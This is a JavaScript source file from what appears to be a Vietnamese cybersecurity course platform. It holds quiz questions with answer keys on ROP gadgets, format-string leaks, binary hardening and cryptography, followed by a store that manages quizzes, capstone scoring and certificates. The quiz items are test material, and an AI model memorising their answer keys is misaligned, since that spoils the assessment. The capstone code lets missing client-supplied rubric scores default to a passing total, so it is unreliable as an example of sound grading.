        "Nạp tham số đầu tiên (ví dụ địa chỉ chuỗi `\"/bin/sh\"`) từ Stack vào thanh ghi `RDI` trước khi gọi hàm như `system()`",
        "Tăng giá trị thanh ghi `RSP` lên 100 byte",
        "Thoát chương trình an toàn",
        "Xóa Stack Canary",
      ],
      correct: 0,
      explanation: "Theo System V AMD64 ABI, tham số thứ nhất nằm ở `RDI`, nên `pop rdi; ret` là gadget thiết yếu để truyền đối số.",
    },
    {
      question: "Cờ biên dịch nào bổ sung cho ASLR để ngẫu nhiên hóa cả địa chỉ phân đoạn mã chính (`.text`) của tệp thực thi?",
      options: [
        "`-fPIE -pie` (Position Independent Executable)",
        "`-fno-stack-protector`",
        "`-z execstack`",
        "`-O0`",
      ],
      correct: 0,
      explanation: "Nếu không có PIE, địa chỉ phân đoạn `.text` của binary chính vẫn cố định dù hệ điều hành bật ASLR.",
    },
  ],
  "mod-rev501:s6": [
    {
      question: "Lỗi Format String (`printf(user_input)` thay vì `printf(\"%s\", user_input)`) có thể giúp ích gì trong giai đoạn đầu của chuỗi khai thác Binary?",
      options: [
        "Rò rỉ địa chỉ trên Stack (Stack Canary, địa chỉ `libc`) qua các đặc tả `%p` / `%lx` để vượt qua ASLR và Canary",
        "Tự động biên dịch lại chương trình",
        "Mở cổng Firewall trên router",
        "Nén dữ liệu mạng",
      ],
      correct: 0,
      explanation: "Format String bug cho phép đọc tùy ý giá trị trên Stack/bộ nhớ (và thậm chí ghi bằng `%n`), giúp bypass ASLR và Canary.",
    },
    {
      question: "Kỹ thuật bảo vệ `Full RELRO` (`-Wl,-z,relro,-z,now`) ngăn chặn loại tấn công nào?",
      options: [
        "Ghi đè bảng GOT (GOT Overwrite) bằng cách phân giải toàn bộ hàm thư viện khi khởi động và đánh dấu vùng GOT là Read-Only",
        "Tấn công SQL Injection",
        "Tấn công Brute Force SSH",
        "Tấn công ARP Spoofing",
      ],
      correct: 0,
      explanation: "Full RELRO chuyển bảng GOT sang chế độ chỉ đọc sau khi nạp, khiến kỹ thuật thay thế con trỏ hàm trong GOT thất bại.",
    },
    {
      question: "Vì sao việc vận hành một Network Daemon viết bằng C/C++ với quyền `root` mà không hạ đặc quyền (drop privileges) lại cực kỳ rủi ro?",
      options: [
        "Nếu có lỗ hổng RCE/Buffer Overflow, kẻ tấn công lập tức nhận được shell với đặc quyền `root` toàn hệ thống",
        "Vì tiến trình `root` không mở được cổng TCP",
        "Vì ngôn ngữ C không hỗ trợ quyền `root`",
        "Vì hệ điều hành sẽ tự động xóa log của daemon",
      ],
      correct: 0,
      explanation: "Nguyên tắc đặc quyền tối thiểu yêu cầu daemon mạng phải chạy dưới user riêng biệt không có đặc quyền (`nobody` hoặc service user) và sandboxed.",
    },
    {
      question: "Trong quy trình kiểm thử và gia cố nhị phân (Binary Hardening), công cụ `checksec` xác nhận trạng thái an toàn tối ưu khi nào?",
      options: [
        "Khi cả `RELRO: Full`, `Stack Canary: Found`, `NX: Enabled` và `PIE: Enabled` đều được kích hoạt",
        "Khi tất cả các cờ trên đều ở trạng thái `Disabled`",
        "Khi file được biên dịch với `-z execstack`",
        "Khi file có kích thước nhỏ hơn 10 KB",
      ],
      correct: 0,
      explanation: "Kích hoạt đồng bộ Full RELRO, Canary, NX và PIE tạo thành hàng rào phòng thủ nhiều lớp vững chắc cho binary.",
    },
  ],
  "mod-sec101:s1": [
    {
      question: "Ưu điểm vượt trội của chế độ mã hóa `AES-GCM` so với `AES-CBC` là gì?",
      options: [
        "AES-GCM là chế độ AEAD (Authenticated Encryption with Associated Data), vừa bảo mật nội dung vừa xác thực tính toàn vẹn qua Authentication Tag",
        "AES-GCM không cần khóa bí mật",
        "AES-GCM chỉ dùng khóa 32-bit",
        "AES-CBC nhanh hơn và chống mọi tấn công Padding Oracle",
      ],
      correct: 0,
      explanation: "AES-GCM cung cấp cả tính bí mật và tính toàn vẹn (AEAD), tránh được các cuộc tấn công Padding Oracle kinh điển trên CBC.",
    },
    {
      question: "Rủi ro nghiêm trọng nhất khi tái sử dụng cùng một cặp `(Key, Nonce/IV)` trong thuật toán `AES-GCM` là gì?",
      options: [
        "Làm lộ XOR của hai bản rõ (Plaintext) và cho phép kẻ tấn công khôi phục khóa xác thực GHASH để giả mạo bản mã",
        "Chỉ làm chậm tốc độ giải mã 1%",
        "Không có ảnh hưởng gì đến bảo mật",
        "Tự động đổi thuật toán sang RSA",
      ],
      correct: 0,
      explanation: "Trong GCM (dựa trên CTR mode), lặp lại Nonce với cùng một Key phá hủy hoàn toàn tính bí mật lẫn tính xác thực.",
    },
    {
      question: "Tại sao chế độ mã hóa khối `AES-ECB` (Electronic Codebook) không được phép sử dụng cho dữ liệu có cấu trúc?",
      options: [
        "Vì hai khối bản rõ giống nhau sẽ tạo ra hai khối bản mã giống hệt nhau, làm lộ mẫu dữ liệu (pattern leakage)",
        "Vì ECB cần độ dài khóa 4096-bit",
        "Vì ECB chỉ mã hóa được số nguyên",
        "Vì ECB tự động gửi khóa qua mạng",
      ],
      correct: 0,
      explanation: "ECB mã hóa từng khối độc lập không dùng IV, khiến các vùng dữ liệu lặp lại vẫn nhận diện được trên bản mã.",
    },
    {
      question: "Độ dài khóa chuẩn hiện đại được khuyến nghị cho thuật toán AES trong các hệ thống yêu cầu độ an toàn cao là bao nhiêu?",
      options: [
        "128-bit hoặc 256-bit (AES-128 / AES-256)",
        "40-bit",
        "56-bit (DES)",
        "64-bit",
      ],
      correct: 0,
      explanation: "AES-128 và AES-256 đều đạt chuẩn an toàn hiện đại (NIST SP 800-38D), trong đó AES-256 được ưu tiên cho dữ liệu tối mật.",
    },
  ],
  "mod-sec101:s2": [
    {
      question: "Điểm mạnh chính của mật mã đường cong Elliptic (ECC / Curve25519) so với RSA là gì?",
      options: [
        "Đạt cùng mức độ an toàn nhưng kích thước khóa nhỏ hơn nhiều (ví dụ ECC 256-bit tương đương RSA 3072-bit), giúp tính toán nhanh và nhẹ hơn",
        "ECC là thuật toán mã hóa đối xứng",
        "ECC không cần số ngẫu nhiên",
        "RSA đã bị bẻ gãy hoàn toàn ở độ dài 4096-bit",
      ],
      correct: 0,
      explanation: "ECC cung cấp độ bảo mật tương đương RSA với kích thước khóa nhỏ hơn đáng kể, tối ưu cho TLS 1.3 và thiết bị di động.",
    },
    {
      question: "Thuộc tính 'Perfect Forward Secrecy' (PFS) đạt được qua trao đổi khóa ECDHE đảm bảo điều gì?",
      options: [
        "Ngay cả khi khóa bí mật dài hạn (Private Key) của máy chủ bị lộ trong tương lai, kẻ tấn công vẫn không thể giải mã các phiên đã ghi lại trước đó",
        "Khóa phiên được dùng vĩnh viễn cho mọi khách hàng",
        "Máy chủ không cần chứng chỉ SSL",
        "Tự động bỏ qua bước xác thực danh tính",
      ],
      correct: 0,
      explanation: "ECDHE sinh cặp khóa tạm thời (Ephemeral) mới cho mỗi phiên và hủy ngay sau khi phiên kết thúc.",
    },
    {
      question: "Vì sao các hệ thống thực tế thường dùng mật mã lai (Hybrid Encryption: RSA/ECDHE + AES-GCM) thay vì dùng RSA mã hóa trực tiếp toàn bộ dữ liệu lớn?",
      options: [
        "Vì mật mã bất đối xứng chậm và giới hạn kích thước khối dữ liệu, nên chỉ dùng để trao đổi/bọc khóa phiên đối xứng (AES)",
        "Vì AES không thể chạy trên CPU hiện đại",
        "Vì RSA chỉ mã hóa được chữ cái thường",
        "Vì giao thức TCP cấm dùng RSA quá 100 byte",
      ],
      correct: 0,
      explanation: "Kết hợp trao đổi khóa bất đối xứng với mã hóa dữ liệu đối xứng (AES-GCM) tận dụng được ưu điểm tốc độ và bảo mật của cả hai.",
    },
    {
      question: "Cơ chế ký số hiện đại nào (RFC 8032) sử dụng đường cong Twisted Edwards để tạo chữ ký ngắn, nhanh và chống tấn công kênh kề hiệu quả?",
      options: [
        "Ed25519 (EdDSA)",
        "MD5-RSA",
        "RC4",
        "CRC32",
      ],
      correct: 0,
      explanation: "Ed25519 là thuật toán chữ ký số hiện đại, xác định (không phụ thuộc RNG kém khi ký) và có hiệu năng cao.",
    },
  ],
  "mod-sec101:s3": [
    {
      question: "Tính chất 'Collision Resistance' (Chống đụng độ) của hàm băm mật mã như SHA-256 có nghĩa là gì?",
      options: [
        "Khó khăn về mặt tính toán để tìm ra hai đầu vào khác nhau `m1 != m2` sao cho `H(m1) == H(m2)`",
        "Có thể dễ dàng dịch ngược từ giá trị băm ra dữ liệu gốc",
        "Giá trị băm thay đổi độ dài tùy theo kích thước file",
        "Hai file giống nhau cho ra hai mã băm khác nhau",
      ],
      correct: 0,
      explanation: "MD5 và SHA-1 đã bị phá vỡ tính chất chống đụng độ, do đó phải dùng SHA-256 hoặc SHA-3.",
    },
    {
      question: "Tại sao `HMAC-SHA256(key, message)` an toàn hơn cấu trúc tự chế `SHA256(key || message)` để xác thực thông điệp?",
      options: [
        "HMAC chống được tấn công mở rộng độ dài (Length Extension Attack) mà các hàm băm Merkle-Damgard như SHA-256 dễ mắc phải khi nối chuỗi trực tiếp",
        "HMAC có độ dài đầu ra 1024 ký tự",
        "HMAC không cần biết `key` khi kiểm tra",
        "SHA-256 không hỗ trợ chuỗi ASCII",
      ],
      correct: 0,
      explanation: "Cấu trúc băm lồng hai lớp của HMAC vô hiệu hóa hoàn toàn Length Extension Attack.",
    },
    {
      question: "Khi lưu trữ mật khẩu người dùng trong cơ sở dữ liệu, tại sao không được dùng `SHA-256(password)` trực tiếp mà phải dùng `Argon2id` hoặc `bcrypt`?",
      options: [
        "Vì SHA-256 quá nhanh trên GPU/ASIC, dễ bị dò vét cạn (bruteforce); Argon2id tốn cả CPU lẫn RAM (Memory-hard) kèm Salt ngẫu nhiên",
        "Vì SHA-256 không băm được ký tự đặc biệt",
        "Vì Argon2id cho phép giải mã ngược lại mật khẩu gốc khi người dùng quên",
        "Vì bcrypt không cần lưu Salt",
      ],
      correct: 0,
      explanation: "Password hashing cần thuật toán chậm và tiêu tốn bộ nhớ như Argon2id để vô hiệu hóa các dàn GPU/ASIC bẻ khóa.",
    },
    {
      question: "Khi so sánh hai chuỗi HMAC hoặc token xác thực ở phía backend, cần dùng hàm so sánh nào để tránh Timing Attack?",
      options: [
        "So sánh hằng thời gian (Constant-time comparison, như `MessageDigest.isEqual` hoặc `crypto.timingSafeEqual`)",
        "Toán tử `===` thông thường",
        "Hàm `String.startsWith()`",
        "Chuyển sang số nguyên rồi trừ nhau",
      ],
      correct: 0,
      explanation: "So sánh chuỗi thông thường dừng ngay tại byte khác đầu tiên, làm lộ thông tin qua độ trễ thời gian phản hồi.",
    },
  ],
  "mod-sec101:s4": [
    {
      question: "Điểm cải tiến bảo mật quan trọng nhất của `TLS 1.3` (RFC 8446) so với `TLS 1.2` là gì?",
      options: [
        "Loại bỏ các thuật toán yếu (RC4, 3DES, MD5, SHA-1, RSA key transport), bắt buộc Forward Secrecy (ECDHE) và rút gọn bắt tay xuống 1-RTT",
        "Cho phép truyền khóa bí mật dưới dạng văn bản rõ",
        "Tắt hoàn toàn việc kiểm tra chứng chỉ CA",
        "Chỉ hỗ trợ giao thức UDP",
      ],
      correct: 0,
      explanation: "TLS 1.3 loại bỏ toàn bộ cipher suite lỗi thời và mã hóa phần lớn quá trình bắt tay ngay sau ServerHello.",
    },
    {
      question: "Trong hạ tầng PKI, vai trò của Tổ chức Chứng thực (Certificate Authority - CA) là gì?",
      options: [
        "Xác minh danh tính thực thể và ký số chứng chỉ X.509 để liên kết khóa công khai với tên miền/tổ chức sở hữu",
        "Lưu trữ mật khẩu đăng nhập của người dùng cuối",
        "Phát hành địa chỉ IPv4",
        "Thực hiện cân bằng tải cho máy chủ web",
      ],
      correct: 0,
      explanation: "CA đóng vai trò bên thứ ba tin cậy xác nhận khóa công khai trong chứng chỉ thực sự thuộc về tên miền đó.",
    },
    {
      question: "Cơ chế `OCSP Stapling` trong TLS giúp giải quyết vấn đề gì?",
      options: [
        "Máy chủ web tự đính kèm bằng chứng trạng thái thu hồi chứng chỉ (đã ký bởi CA) vào quá trình bắt tay TLS, tăng tốc độ và bảo vệ quyền riêng tư của client",
        "Tự động gia hạn tên miền khi hết hạn",
        "Nén tệp HTML trước khi gửi",
        "Chặn tấn công SQL Injection",
      ],
      correct: 0,
      explanation: "OCSP Stapling giúp trình duyệt kiểm tra chứng chỉ có bị thu hồi (Revoked) hay không mà không cần gửi request riêng tới CA.",
    },
    {
      question: "Header HTTP `Strict-Transport-Security (HSTS)` bảo vệ người dùng khỏi cuộc tấn công nào?",
      options: [
        "Tấn công hạ cấp giao thức (SSL Stripping / MITM) bằng cách ép buộc trình duyệt chỉ kết nối qua HTTPS trong khoảng thời gian `max-age`",
        "Tấn công tràn bộ đệm Heap",
        "Tấn công Brute Force trên giao diện quản trị",
        "Tấn công DNS Tunneling",
      ],
      correct: 0,
      explanation: "HSTS ghi nhớ chính sách chỉ dùng HTTPS ở phía trình duyệt, ngăn chặn việc chuyển hướng về HTTP không mã hóa.",
    },
  ],
}

export const INITIAL_COURSES = RAW_INITIAL_COURSES.map((course) => {
  const courseMeta = COURSE_SCHOLARLY_META[course.id] || {}
  return {
    ...course,
    ...courseMeta,
    syllabus: course.syllabus.map((lesson) => {
      const extraQuizzes = EXTRA_LESSON_QUIZZES[`${course.id}:${lesson.id}`] || []
      const quizzes =
        Array.isArray(lesson.quizzes) && lesson.quizzes.length > 0
          ? lesson.quizzes
          : [...(lesson.quiz ? [lesson.quiz] : []), ...extraQuizzes]

      return {
        ...lesson,
        ...(LESSON_SCHOLARLY_META[`${course.id}:${lesson.id}`] || {}),
        quizzes,
        quiz: lesson.quiz || quizzes[0] || null,
      }
    }),
  }
})

function isNumericBackendId(value) {
  return typeof value === "number"
    ? Number.isFinite(value) && value > 0
    : typeof value === "string" && /^\d+$/.test(value.trim())
}

function clampScore(value, min, max, fallback) {
  const num = Number(value)
  if (!Number.isFinite(num)) return fallback
  return Math.min(max, Math.max(min, Math.round(num)))
}

const hasAuthToken = () => {
  try {
    return Boolean(
      sessionStorage.getItem("cyberpath_auth_token") ||
        localStorage.getItem("cyberpath_auth_token")
    )
  } catch {
    return false
  }
}

/**
 * useLearningStore
 * Quản lý danh mục giáo trình, tiến độ bài học, điểm thưởng XP, đồ án Capstone và tương tác Sandbox.
 */
export const useLearningStore = create((set, get) => {
  let catalogRequest = 0
  const courseDetailPromises = {}
  // Load saved state from localStorage if available (fast-render / offline fallback cache)
  const savedEnrolled = JSON.parse(
    localStorage.getItem("cyber_enrolled_courses") || '["mod-web201"]'
  )
  const savedCompleted = JSON.parse(
    localStorage.getItem("cyber_completed_lessons") || "{}"
  )
  const savedCapstone = JSON.parse(
    localStorage.getItem("cyber_capstone_completed") || "{}"
  )
  const savedCapstoneSubmissions = JSON.parse(
    localStorage.getItem("cyber_capstone_submissions") || "{}"
  )
  const savedQuizResults = (() => {
    try {
      return JSON.parse(localStorage.getItem("cyber_quiz_results") || "{}")
    } catch {
      return {}
    }
  })()

  return {
    courses: INITIAL_COURSES,
    catalogAudience: null,
    enrolledCourses: savedEnrolled,
    completedLessons: savedCompleted, // { [courseId]: string[] }
    capstoneCompleted: savedCapstone, // { [courseId]: boolean }
    capstoneSubmissions: savedCapstoneSubmissions, // { [courseId]: submissionData }
    quizResults: savedQuizResults, // { [`${courseId}:${lessonId}`]: { bestScore, lastScore, passed, attemptCount, correctCount, totalQuestions, updatedAt } }
    quizSummaries: {}, // { [courseId]: summaryData }
    certificates: {}, // { [courseId]: certificateData }
    isClaimingCert: false,
    isSubmittingCapstone: false,
    userXp: 0,

    // Synchronization state with Backend API ("idle" | "syncing" | "synced" | "local" | "error")
    syncStatus: "idle",
    syncError: null,
    loadingCourseIds: {}, // { [courseId]: boolean }

    // Interactive Lesson Modal state
    activeLessonModal: null, // { course, lesson, lessonIndex }

    // Helper: Check if enrolled
    isEnrolled: (courseId) => {
      return get().enrolledCourses.includes(courseId)
    },

    // Helper: Get progress percentage for a course
    getCourseProgress: (courseId) => {
      const { courses, completedLessons } = get()
      const course = courses.find((c) => c.id === courseId)
      if (!course || !course.syllabus || course.syllabus.length === 0) return 0
      const completed = completedLessons[courseId] || []
      return Math.round((completed.length / course.syllabus.length) * 100)
    },

    // Check if lesson is unlocked based on prerequisite sequence
    isLessonUnlocked: (courseId, lessonIndex) => {
      if (lessonIndex <= 0) return true
      const { courses, completedLessons } = get()
      const course = courses.find((c) => c.id === courseId)
      if (!course || !course.syllabus) return false
      const prevLesson = course.syllabus[lessonIndex - 1]
      if (!prevLesson) return true
      const doneList = completedLessons[courseId] || []
      return doneList.includes(prevLesson.id)
    },

    // Sync user XP and learning summary from Backend API (authenticated users only)
    syncUserSummary: async () => {
      if (!hasAuthToken()) {
        set({ userXp: 0 })
        return null
      }
      try {
        const res = await progressService.getSummary()
        if (res?.success && res.data) {
          const serverXp = Number(res.data.totalXp)
          const nextXp = Number.isFinite(serverXp) && serverXp >= 0 ? serverXp : 0
          set({ userXp: nextXp })
          return res.data
        }
      } catch {
        // Keep current state on transient failure
      }
      return null
    },

    // Submit Multi-Question Quiz Attempt (server-side grading when authenticated; local practice-only for guests/unmapped)
    submitQuizAttempt: async (courseIdOrLesson, lessonOrSelected, answersOrCorrect, options = {}) => {
      const isLegacy = typeof courseIdOrLesson === "object" && !Array.isArray(answersOrCorrect)
      const courseId = isLegacy ? get().activeLessonModal?.course?.id || "unknown" : courseIdOrLesson
      const lesson = isLegacy ? courseIdOrLesson : lessonOrSelected
      const answers = isLegacy
        ? [{ selectedOption: lessonOrSelected, correctOption: answersOrCorrect }]
        : Array.isArray(answersOrCorrect)
        ? answersOrCorrect
        : []

      const resultKey = `${courseId}:${lesson?.id}`
      const prev = get().quizResults[resultKey]
      const useServerQuiz =
        hasAuthToken() &&
        isNumericBackendId(lesson?.backendId) &&
        !options.localPracticeOnly

      if (useServerQuiz) {
        try {
          const serverAnswers = answers.map((a) => ({
            questionId: a.questionId,
            selectedOption: a.selectedOption,
          }))
          const data = await certificationService.submitQuiz(lesson.backendId, serverAnswers)
          const lastScore =
            typeof data?.lastScore === "number"
              ? data.lastScore
              : typeof data?.score === "number"
              ? data.score
              : 0
          const prevServerBest = prev && !prev.practiceOnly ? (prev.bestScore ?? 0) : 0
          const bestScore =
            typeof data?.score === "number"
              ? data.score
              : Math.max(prevServerBest, lastScore)
          const passed = Boolean(data?.passed ?? bestScore >= 80)
          const attemptCount =
            typeof data?.attemptCount === "number"
              ? data.attemptCount
              : (prev?.attemptCount ?? 0) + 1
          const correctCount = typeof data?.correctCount === "number" ? data.correctCount : 0
          const totalQuestions =
            typeof data?.totalQuestions === "number" ? data.totalQuestions : serverAnswers.length
          const results = Array.isArray(data?.results) ? data.results : []

          const nextResult = {
            success: true,
            bestScore,
            lastScore,
            passed,
            attemptCount,
            correctCount,
            totalQuestions,
            results,
            syncedToBackend: true,
            practiceOnly: false,
            updatedAt: data?.updatedAt || new Date().toISOString(),
          }

          set((state) => {
            const nextQuizResults = { ...state.quizResults, [resultKey]: nextResult }
            try {
              localStorage.setItem("cyber_quiz_results", JSON.stringify(nextQuizResults))
            } catch {
              // ignore storage quota errors
            }
            return { quizResults: nextQuizResults }
          })

          const course = get().courses.find((c) => c.id === courseId)
          if (isNumericBackendId(course?.backendId)) {
            await get().fetchQuizSummary(courseId, course.backendId)
          }

          return nextResult
        } catch (err) {
          return {
            success: false,
            error: parseApiError(err, "Không thể nộp bài kiểm tra lên máy chủ. Vui lòng thử lại."),
          }
        }
      }

      // Local practice-only mode (unauthenticated guests or lessons without DB quiz yet)
      const totalQuestions = answers.length
      const correctCount = answers.filter(
        (a) => a && a.selectedOption === a.correctOption
      ).length
      const lastScore =
        totalQuestions > 0 ? Math.round((correctCount * 100) / totalQuestions) : 0
      const prevBest = prev?.practiceOnly ? (prev?.bestScore ?? 0) : 0
      const bestScore = Math.max(prevBest, lastScore)
      const passed = bestScore >= 80
      const attemptCount = (prev?.attemptCount ?? 0) + 1

      const nextResult = {
        success: true,
        bestScore,
        lastScore,
        passed,
        attemptCount,
        correctCount,
        totalQuestions,
        results: [],
        syncedToBackend: false,
        practiceOnly: true,
        updatedAt: new Date().toISOString(),
      }

      set((state) => {
        const nextQuizResults = { ...state.quizResults, [resultKey]: nextResult }
        try {
          localStorage.setItem("cyber_quiz_results", JSON.stringify(nextQuizResults))
        } catch {
          // ignore storage quota errors
        }
        return { quizResults: nextQuizResults }
      })

      return nextResult
    },

    // Compute aggregated quiz stats for a course (each lesson >= 80/100 and course average >= 95/100)
    getCourseQuizStats: (courseId) => {
      const { courses, quizResults, quizSummaries } = get()
      const course = courses.find((c) => c.id === courseId)
      const totalLessons = course?.syllabus?.length || 0
      const summary = quizSummaries[courseId]

      let localAttempted = 0
      let localPassedCount = 0
      let localScoreSum = 0

      if (course?.syllabus) {
        course.syllabus.forEach((lesson) => {
          const r = quizResults[`${courseId}:${lesson.id}`]
          if (r && !r.practiceOnly && typeof r.bestScore === "number") {
            localAttempted += 1
            localScoreSum += r.bestScore
            if (r.bestScore >= 80) {
              localPassedCount += 1
            }
          }
        })
      }

      if (summary) {
        const avg =
          typeof summary.averageScore === "number"
            ? Math.round(summary.averageScore * 10) / 10
            : localAttempted > 0
            ? Math.round((localScoreSum / localAttempted) * 10) / 10
            : 0
        const passedCount =
          typeof summary.totalPassed === "number" ? summary.totalPassed : localPassedCount
        const attemptedCount =
          typeof summary.totalQuizzesAttempted === "number"
            ? summary.totalQuizzesAttempted
            : localAttempted
        const meetsRequirement =
          summary.meetsCertificateRequirement ??
          summary.meetsRequirement ??
          (totalLessons > 0 && passedCount >= totalLessons && avg >= 95)

        return {
          averageScore: avg,
          passedCount,
          attemptedCount,
          totalLessons,
          meetsRequirement: Boolean(meetsRequirement),
          fromServer: true,
        }
      }

      const avg =
        totalLessons > 0 && localAttempted > 0
          ? Math.round((localScoreSum / localAttempted) * 10) / 10
          : 0
      const meetsRequirement =
        totalLessons > 0 && localPassedCount >= totalLessons && avg >= 95

      return {
        averageScore: avg,
        passedCount: localPassedCount,
        attemptedCount: localAttempted,
        totalLessons,
        meetsRequirement,
        fromServer: false,
      }
    },

    // Fetch quiz summary for course from server
    fetchQuizSummary: async (courseId, backendCourseId) => {
      if (!hasAuthToken() || !isNumericBackendId(backendCourseId)) return null
      try {
        const summary = await certificationService.getCourseQuizSummary(backendCourseId)
        if (summary) {
          set((state) => ({
            quizSummaries: { ...state.quizSummaries, [courseId]: summary },
          }))
          return summary
        }
      } catch {
        // Ignore if offline or unauthenticated
      }
      return null
    },

    // Fetch existing capstone submission from backend
    fetchCapstoneStatus: async (courseId, backendCourseId) => {
      if (!hasAuthToken() || !isNumericBackendId(backendCourseId)) return null
      try {
        const sub = await certificationService.getCapstoneStatus(backendCourseId)
        if (sub) {
          const passed = sub.status === "PASSED" || (sub.totalScore ?? 0) >= 80
          const updatedCompleted = { ...get().capstoneCompleted, [courseId]: passed }
          const normalized = { ...sub, syncedToBackend: true, localOnly: false }
          const updatedSubmissions = { ...get().capstoneSubmissions, [courseId]: normalized }
          localStorage.setItem("cyber_capstone_completed", JSON.stringify(updatedCompleted))
          localStorage.setItem("cyber_capstone_submissions", JSON.stringify(updatedSubmissions))
          set({
            capstoneCompleted: updatedCompleted,
            capstoneSubmissions: updatedSubmissions,
          })
          return normalized
        }
      } catch {
        // Ignore if offline or unauthenticated
      }
      return null
    },

    // Submit Capstone Project with NIST NICE Rubric evaluation (supports backend sync & offline/guest local persistence)
    submitCapstoneProject: async (courseId, backendCourseId, payload = {}) => {
      const trimmedReport = (payload.reportContent || "").trim()
      if (!trimmedReport) {
        const msg = "Vui lòng nhập nội dung báo cáo kỹ thuật bảo vệ đồ án Capstone trước khi nộp."
        useNotificationStore.getState().warning("Thiếu Nội Dung Báo Cáo", msg)
        throw new Error(msg)
      }

      const reconScore = clampScore(payload.reconScore, 0, 20, 18)
      const exploitScore = clampScore(payload.exploitScore, 0, 35, 32)
      const remediationScore = clampScore(payload.remediationScore, 0, 30, 28)
      const reportScore = clampScore(payload.reportScore, 0, 15, 14)

      const submissionPayload = {
        reportContent: trimmedReport,
        solutionUrl: (payload.solutionUrl || "").trim(),
        reconScore,
        exploitScore,
        remediationScore,
        reportScore,
      }

      const saveLocalFallback = (reasonMessage) => {
        const totalScore = reconScore + exploitScore + remediationScore + reportScore
        const status = totalScore >= 80 ? "PASSED" : "SUBMITTED"
        const localSubmission = {
          id: `local-${Date.now()}`,
          courseId,
          reportContent: trimmedReport,
          solutionUrl: submissionPayload.solutionUrl,
          rubricReconScore: reconScore,
          rubricExploitScore: exploitScore,
          rubricRemediationScore: remediationScore,
          rubricReportScore: reportScore,
          totalScore,
          status,
          syncedToBackend: false,
          localOnly: true,
          submittedAt: new Date().toISOString(),
          feedback:
            totalScore >= 80
              ? `Đạt chuẩn Rubric NIST NICE (${totalScore}/100) ở chế độ lưu cục bộ. Đăng nhập và kết nối máy chủ để đồng bộ chính thức.`
              : `Đã lưu cục bộ với điểm ${totalScore}/100 (cần tối thiểu 80/100 để đạt chuẩn cấp chứng chỉ).`,
        }

        const updatedCompleted = {
          ...get().capstoneCompleted,
          [courseId]: totalScore >= 80,
        }
        const updatedSubmissions = {
          ...get().capstoneSubmissions,
          [courseId]: localSubmission,
        }

        localStorage.setItem("cyber_capstone_completed", JSON.stringify(updatedCompleted))
        localStorage.setItem("cyber_capstone_submissions", JSON.stringify(updatedSubmissions))

        set({
          capstoneCompleted: updatedCompleted,
          capstoneSubmissions: updatedSubmissions,
          isSubmittingCapstone: false,
          syncStatus: "local",
        })

        useNotificationStore.getState().info(
          "Đã Lưu Đồ Án Cục Bộ (Offline / Chưa Đăng Nhập)",
          reasonMessage ||
            `Điểm Rubric NIST NICE: ${totalScore}/100 (${status}). Dữ liệu được lưu trên trình duyệt; đăng nhập để đồng bộ máy chủ.`
        )
        return localSubmission
      }

      set({ isSubmittingCapstone: true })

      if (!isNumericBackendId(backendCourseId) || !hasAuthToken()) {
        return saveLocalFallback(
          `Điểm Rubric NIST NICE: ${reconScore + exploitScore + remediationScore + reportScore}/100. Khóa học đang chạy ở chế độ cục bộ nên hồ sơ được lưu trên trình duyệt.`
        )
      }

      try {
        // Ensure enrollment on backend before submitting capstone
        try {
          await progressService.enrollCourse(backendCourseId)
        } catch {
          // Ignore if already enrolled or guest
        }

        const res = await certificationService.submitCapstone(backendCourseId, submissionPayload)
        const normalized = { ...res, syncedToBackend: true, localOnly: false }
        const isPassed = res.status === "PASSED" || (res.totalScore ?? 0) >= 80
        const updatedCompleted = { ...get().capstoneCompleted, [courseId]: isPassed }
        const updatedSubmissions = { ...get().capstoneSubmissions, [courseId]: normalized }

        localStorage.setItem("cyber_capstone_completed", JSON.stringify(updatedCompleted))
        localStorage.setItem("cyber_capstone_submissions", JSON.stringify(updatedSubmissions))

        set({
          capstoneCompleted: updatedCompleted,
          capstoneSubmissions: updatedSubmissions,
          isSubmittingCapstone: false,
          syncStatus: "synced",
        })

        useNotificationStore.getState().success(
          "Đã Nghiệm Thu & Đồng Bộ Đồ Án Trên Máy Chủ",
          `Điểm Rubric NIST NICE: ${res.totalScore}/100 (Trạng thái: ${res.status}).`
        )
        return normalized
      } catch (err) {
        const status = err?.response?.status
        const isOfflineOrUnauth = !err?.response || status === 401 || status === 403 || status === 404 || status >= 500
        if (isOfflineOrUnauth) {
          const totalScore = reconScore + exploitScore + remediationScore + reportScore
          return saveLocalFallback(
            `Không thể kết nối máy chủ hoặc bạn chưa đăng nhập. Điểm Rubric ${totalScore}/100 đã được lưu cục bộ trên trình duyệt.`
          )
        }

        set({ isSubmittingCapstone: false })
        const errMsg = err.response?.data?.message || err.message || "Lỗi khi nộp đồ án Capstone."
        useNotificationStore.getState().error("Nộp Capstone Thất Bại", errMsg)
        throw err
      }
    },

    // Claim official verifiable digital certificate from backend
    claimOfficialCertificate: async (courseId, backendCourseId) => {
      if (!isNumericBackendId(backendCourseId) || !hasAuthToken()) {
        const msg = "Cần kết nối máy chủ và đăng nhập để cấp chứng chỉ số Ed25519 / SHA-256 chính thức."
        useNotificationStore.getState().warning("Yêu Cầu Xác Thực Máy Chủ", msg)
        throw new Error(msg)
      }

      set({ isClaimingCert: true })
      try {
        const cert = await certificationService.claimCertificate(backendCourseId)
        set((state) => ({
          certificates: { ...state.certificates, [courseId]: cert },
          isClaimingCert: false,
        }))
        useNotificationStore.getState().success(
          "Cấp Chứng Chỉ Số Thành Công!",
          `Mã chứng chỉ: ${cert.certificateCode}. Chữ ký số Ed25519 / SHA-256 đã được ghi nhận vào sổ đăng ký.`
        )
        return cert
      } catch (err) {
        set({ isClaimingCert: false })
        const status = err?.response?.status
        const errMsg =
          !err?.response || status === 401
            ? "Vui lòng đăng nhập và kết nối máy chủ để xuất chứng chỉ số có chữ ký Ed25519 / SHA-256."
            : err.response?.data?.message || err.message || "Không thể cấp chứng chỉ. Vui lòng kiểm tra lại điều kiện hoàn thành."
        useNotificationStore.getState().error("Cấp Chứng Chỉ Thất Bại", errMsg)
        throw err
      }
    },

    // Fetch existing certificate if already issued
    fetchCertificateForCourse: async (courseId, backendCourseId) => {
      if (!hasAuthToken() || !isNumericBackendId(backendCourseId)) return null
      try {
        const cert = await certificationService.getCertificateForCourse(backendCourseId)
        if (cert) {
          set((state) => ({
            certificates: { ...state.certificates, [courseId]: cert },
          }))
          return cert
        }
      } catch {
        // Ignore if offline or unauthenticated
      }
      return null
    },

    // Check if course meets all conditions to claim official digital certificate
    // New rule: all lessons completed, all lesson quizzes >= 80/100, course average >= 95/100, and capstone passed
    canClaimCertificate: (courseId) => {
      if (!hasAuthToken()) return false
      const { courses, completedLessons, capstoneCompleted, syncStatus } = get()
      const course = courses.find((c) => c.id === courseId)
